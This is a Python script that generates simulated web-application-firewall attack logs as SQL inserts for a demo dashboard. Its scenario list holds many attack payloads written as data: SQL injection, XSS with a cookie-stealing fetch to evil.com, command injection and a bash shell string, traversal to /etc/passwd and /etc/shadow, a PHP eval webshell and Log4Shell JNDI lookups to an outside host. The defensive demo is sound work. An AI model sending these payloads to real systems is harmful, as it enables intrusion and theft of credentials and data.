# -*- coding: utf-8 -*-
"""生成 100 条仿真攻击日志(waf_logs),用于演示大屏/日志检索。
输出 docker/demo-attacks.sql,可重复执行(INSERT IGNORE,log_id 固定种子)。
用法: python docker/gen_demo_logs.py
"""
import io
import random
import uuid

random.seed(20261201)
NS = uuid.UUID('11111111-2222-3333-4444-555555555555')  # 固定命名空间 -> 可复现的 uuid

HOST = 'www.miniwaf-demo.com'
UA_CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
UA_PHONE = 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1'

def headers(ua, extra=''):
    return ('Host: ' + HOST + '\nConnection: keep-alive\nUser-Agent: ' + ua +
            '\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\n' +
            'Accept-Language: zh-CN,zh;q=0.9\n' + extra)

# (描述, method, uri, body, headers_extra/UA, rule_id, attack_type, danger, action)
SCENARIOS = [
    # SQL 注入
    ('sqli_union',  'GET',  "/index.php?id=1'+union+select+1,2,3--", '', UA_CHROME, 1001, 1, 4, 'block'),
    ('sqli_or',     'GET',  "/news.php?id=1'+or+'1'%3d'1", '', UA_CHROME, 1001, 1, 4, 'block'),
    ('sqli_sleep',  'GET',  "/api/user?id=1'+and+sleep(5)--", '', UA_CHROME, 1001, 1, 4, 'block'),
    ('sqli_schema', 'GET',  "/search.php?kw=1'+and+1%3d1+union+select+table_name+from+information_schema.tables--", '', UA_CHROME, 1001, 1, 4, 'block'),
    ('sqli_post',   'POST', '/login.php', 'username=admin'+chr(39)+'+union+select+1,2,3--&password=x', UA_CHROME, 1002, 1, 4, 'block'),
    ('sqli_bench',  'GET',  "/product.php?uid=2'+and+benchmark(5000000,sha1(1))--", '', UA_PHONE, 1001, 1, 4, 'block'),
    ('sqli_drop',   'POST', '/api/data', '{"id":"1;drop table users"}', UA_CHROME, 1002, 1, 4, 'block'),
    # XSS
    ('xss_script',  'GET',  '/search?q=<script>alert(1)</script>', '', UA_CHROME, 1003, 2, 4, 'block'),
    ('xss_onerror', 'GET',  '/?name=<img src=x onerror=alert(document.cookie)>', '', UA_CHROME, 1003, 2, 4, 'block'),
    ('xss_svg',     'GET',  '/comment?c=<svg onload=alert(1)>', '', UA_PHONE, 1003, 2, 4, 'block'),
    ('xss_js_uri',  'GET',  '/redirect?url=javascript:alert(1)', '', UA_CHROME, 1003, 2, 4, 'block'),
    ('xss_body',    'POST', '/feedback', 'content=<script>fetch("//evil.com/"+document.cookie)</script>', UA_CHROME, 1004, 2, 4, 'block'),
    # 命令注入
    ('cmdi_cat',    'GET',  '/ping?ip=127.0.0.1;cat /etc/passwd', '', UA_CHROME, 1005, 5, 4, 'block'),
    ('cmdi_whoami', 'GET',  '/tool?cmd=1|whoami', '', UA_CHROME, 1005, 5, 4, 'block'),
    ('cmdi_eval',   'POST', '/api/run', 'code=eval(system("id"))', UA_CHROME, 1006, 5, 4, 'block'),
    ('cmdi_sh',     'GET',  '/diagnose?host=x;/bin/bash -i', '', UA_PHONE, 1005, 5, 4, 'block'),
    # 路径穿越/敏感文件
    ('trav_passwd', 'GET',  '/download?file=../../etc/passwd', '', UA_CHROME, 1007, 7, 4, 'block'),
    ('trav_shadow', 'GET',  '/static/../../../etc/shadow', '', UA_CHROME, 1025, 7, 4, 'block'),
    ('trav_win',    'GET',  '/read?path=..%2f..%2fwindows/win.ini', '', UA_CHROME, 1008, 7, 4, 'block'),
    ('trav_webinf', 'GET',  '/app/../../WEB-INF/web.xml', '', UA_CHROME, 1025, 7, 4, 'block'),
    ('sens_env',    'GET',  '/.env', '', UA_CHROME, 1025, 7, 4, 'block'),
    ('sens_git',    'GET',  '/.git/config', '', UA_CHROME, 1025, 7, 4, 'block'),
    # Webshell/恶意上传
    ('upload_php',  'POST', '/upload', 'filename=shell.php&content=<?php eval($_POST[x]);?>', UA_CHROME, 1009, 11, 4, 'block'),
    ('upload_jsp',  'POST', '/file/upload', 'filename=cmd.jsp', UA_CHROME, 1009, 11, 4, 'block'),
    # 扫描器 UA
    ('scan_sqlmap', 'GET',  '/index.php?id=1', '', 'sqlmap/1.7.2#stable (https://sqlmap.org)', 1017, 9, 3, 'block'),
    ('scan_nikto',  'GET',  '/', '', 'Mozilla/5.00 (Nikto/2.5.0)', 1017, 9, 3, 'block'),
    ('scan_nmap',   'GET',  '/admin.php', '', 'Mozilla/5.0 (Nmap Scripting Engine)', 1017, 9, 3, 'block'),
    ('scan_nuclei', 'GET',  '/api/v1/config', '', 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)', 1017, 9, 3, 'block'),
    ('scan_gobuster','GET', '/backup', '', 'gobuster/3.6', 1017, 9, 3, 'block'),
    # SSRF / XXE / Log4Shell
    ('ssrf_file',   'GET',  '/fetch?url=file:///etc/passwd', '', UA_CHROME, 1030, 12, 4, 'block'),
    ('ssrf_dict',   'GET',  '/proxy?u=dict://127.0.0.1:6379/info', '', UA_CHROME, 1030, 12, 4, 'block'),
    ('xxe_body',    'POST', '/api/xml', '<!DOCTYPE x [<!ENTITY y SYSTEM "file:///etc/passwd">]><x>&y;</x>', UA_CHROME, 1032, 6, 3, 'block'),
    ('log4shell',   'GET',  '/api/info', '', UA_CHROME, 1033, 5, 4, 'block'),  # header 中带 ${jndi}
    # 仅记录类
    ('login_try',   'POST', '/login', 'username=admin&password=123456', UA_CHROME, 1012, 10, 3, 'log'),
    ('html_submit', 'POST', '/post', 'title=hi&content=<form action="//evil.com"><input name=x>', UA_CHROME, 1020, 2, 2, 'log'),
    ('inner_scan',  'GET',  '/api/probe?target=192.168.1.10:8080', '', UA_CHROME, 1034, 12, 2, 'log'),
]

# 攻击者 IP 池: (ip, city) —— 城市名与大屏 CITY_COORDS 键一致
IPS = [
    ('203.0.113.45',  '上海市'),  ('203.0.113.45',  '上海市'),
    ('198.51.100.23', '北京市'),  ('198.51.100.23', '北京市'),
    ('116.226.17.88', '南京市'),  ('122.240.33.101','杭州市'),
    ('183.195.64.12', '广州市'),  ('58.246.112.30', '上海市'),
    ('114.80.166.20', '上海市'),  ('220.181.38.148','北京市'),
    ('125.118.9.77',  '杭州市'),  ('27.128.45.200', '石家庄市'),
    ('113.62.210.8',  '广州市'),  ('180.163.220.41','上海市'),
    ('1.85.201.133',  '西安市'),  ('36.99.44.201',  '郑州市'),
    ('111.206.77.5',  '北京市'),  ('223.104.91.7',  '长沙市'),
    ('124.226.33.90', '南宁市'),  ('118.112.55.30', '成都市'),
    ('1.202.66.118',  '北京市'),  ('219.141.236.7', '北京市'),
    ('117.136.88.20', '未知'),    ('10.0.0.88',     '未知'),
]

def rand_ts():
    """过去 24 小时内的时间戳,带一个 2 小时前的小爆发"""
    import time
    now = int(time.time() * 1000)
    if random.random() < 0.15:
        return now - int(2 * 3600 * 1000) - random.randint(0, 600_000)   # 爆发段
    return now - random.randint(0, 24 * 3600 * 1000)

def esc(v):
    return str(v).replace('\\', '\\\\').replace("'", "''")

rows = []
for i in range(100):
    sc = SCENARIOS[i % len(SCENARIOS)] if i >= len(SCENARIOS) else SCENARIOS[i]
    # 30 条之后按权重重复高频场景,制造 Top IP/URI 的层次感
    if i >= len(SCENARIOS):
        weights = [6,4,4,3,3,2,2, 4,4,2,2,3, 3,2,2,2, 3,2,2,2,2,2, 2,2, 3,3,3,3,2, 2,2,2,2, 3,2,2]
        sc = random.choices(SCENARIOS, weights=weights)[0]
    name, method, uri, body, ua, rule_id, atype, danger, action = sc
    ip, city = random.choice(IPS)
    ts = rand_ts()
    log_id = str(uuid.uuid5(NS, str(i) + name + str(ts)))

    req_h = headers(ua)
    if name == 'log4shell':
        req_h = headers(ua, 'X-Api-Version: ${jndi:ldap://47.98.12.7:1389/Exploit}\nX-Forwarded-For: ${jndi:ldap://47.98.12.7:1389/a}')
    if action == 'block':
        resp_status, resp_body = 0, '无响应，请求被拦截'
    else:
        resp_status, resp_body = 200, ''

    rows.append((log_id, 1, ip, str(random.randint(10240, 65000)), city, method, HOST, uri,
                 req_h, body, '', resp_body, atype, danger, rule_id, action, resp_status, ts))

rows.sort(key=lambda r: r[17])

def ins(r):
    (log_id, site, ip, port, city, method, host, uri, rh, rb, resp_h, resp_b,
     atype, danger, rule_id, action, resp_status, ts) = r
    return ("INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, "
            "host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, "
            "danger_level, rule_id, action, response_status, log_time) VALUES (" +
            ", ".join([
                "'" + esc(log_id) + "'", str(site), "'" + esc(ip) + "'", "'" + port + "'", "'" + esc(city) + "'",
                "'" + esc(method) + "'", "'" + esc(host) + "'", "'" + esc(uri) + "'", "'" + esc(rh) + "'",
                "'" + esc(rb) + "'", "'" + esc(resp_h) + "'", "'" + esc(resp_b) + "'", str(atype),
                str(danger), str(rule_id), "'" + esc(action) + "'", str(resp_status), str(ts)]) + ");\n")

if __name__ == '__main__':
    sql = 'SET NAMES utf8mb4;\n' + ''.join(ins(r) for r in rows)
    io.open('docker/demo-attacks.sql', 'w', encoding='utf-8').write(sql)
    print('generated', len(rows), 'rows -> docker/demo-attacks.sql')
